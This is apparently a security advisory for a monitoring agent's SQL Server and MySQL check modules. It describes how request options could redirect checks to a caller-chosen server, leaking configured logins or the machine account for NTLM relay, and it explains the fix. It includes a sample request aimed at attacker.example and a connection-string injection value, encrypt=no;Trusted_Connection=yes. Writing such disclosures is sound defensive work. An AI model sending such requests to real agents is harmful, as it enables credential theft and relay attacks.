---
title: "SQL checks could send the configured login, or the machine account, to a caller-chosen server"
fixed_in: next
severity: "Medium"
modules: [CheckMSSQL, CheckMySQL]
action: conditional
---
Every `check_mssql*` and `check_mysql*` command starts from the connection
configured under `/settings/mssql` or `/settings/mysql` and then applies the
request's connection options on top. `server=` / `host=` / `port=` (and, for
SQL Server, `driver=`, `connection-string=`, `trust-cert=` and `encrypt=`)
moved the destination or weakened how it is authenticated, while the
configured credentials stayed in place. Any principal allowed to run the
module's checks could therefore have the agent authenticate to a server of
its choosing:

```
GET /api/v1/queries/check_mssql/commands/execute?server=attacker.example
```

- **CheckMSSQL** with a configured `user` / `password` sent that SQL login
  in the TDS login to the named server. With none configured - the default -
  the connection uses Windows integrated authentication, so the agent
  authenticated as its own account (LocalSystem: the machine account) to the
  caller's host, which is an NTLM relay vector. `trust-cert` is on by default,
  so the server certificate was not validated either way.
- **CheckMySQL** sent the configured `user` / `password`, or the `[client]`
  credentials of the configured `defaults file`, to the named host.

The checks are reachable over REST with `queries.execute` (both seeded roles
carry it, and the core permission policy is off by default), and over NRPE
with the non-default `allow arguments = true`.

A request now either uses the configured connection or describes its own, and
the two never mix:

- **Configured connection.** A request that names none of the destination
  options connects as configured and may only choose the database, the
  timeouts, or a login of its own for that server.
- **The request's own connection.** Naming `server=`, `driver=`, `encrypt=` or
  `trust-cert=` (SQL Server) or `host=`, `port=` or `tls=` (MySQL) requires the
  request's own `user=` and `password=`, or it is refused before anything is
  contacted. Nothing credential-bearing is carried over: not the configured
  login, not integrated authentication (a SQL Server request must name a
  non-empty user), not a configured SQL Server `connection string`, not the
  MySQL `defaults file` or `socket`.
- **`connection-string` is no longer a request option.** A connection string
  picks its own authentication, `Trusted_Connection=yes` included, so it is
  configured only as `connection string` in `/settings/mssql`.

CheckMSSQL also validates the two connection values it does not brace-quote:
`encrypt` must be one of `yes`, `no`, `true`, `false`, `mandatory`, `optional`
or `strict`, and `driver` must not contain `;`, `{`, `}` or a control
character. Either could otherwise end its attribute and append its own -
`encrypt=no;Trusted_Connection=yes` would turn a request's own SQL login into
integrated authentication as the agent's account.

CheckMSSQL also gains `trust server certificate` (default `true`, the previous
behaviour) and `encrypt` settings, so certificate validation for the
configured connection is set where that connection is.

**What to do:** a request that names its own server, port, driver or
transport option without its own `user=` and `password=` now fails, as does
`connection-string=`. Pass the credentials with the request, or configure the
connection in `/settings/mssql` / `/settings/mysql` and leave those options
out. Where the SQL Server instance has a certificate the agent trusts, set
`trust server certificate = false`.
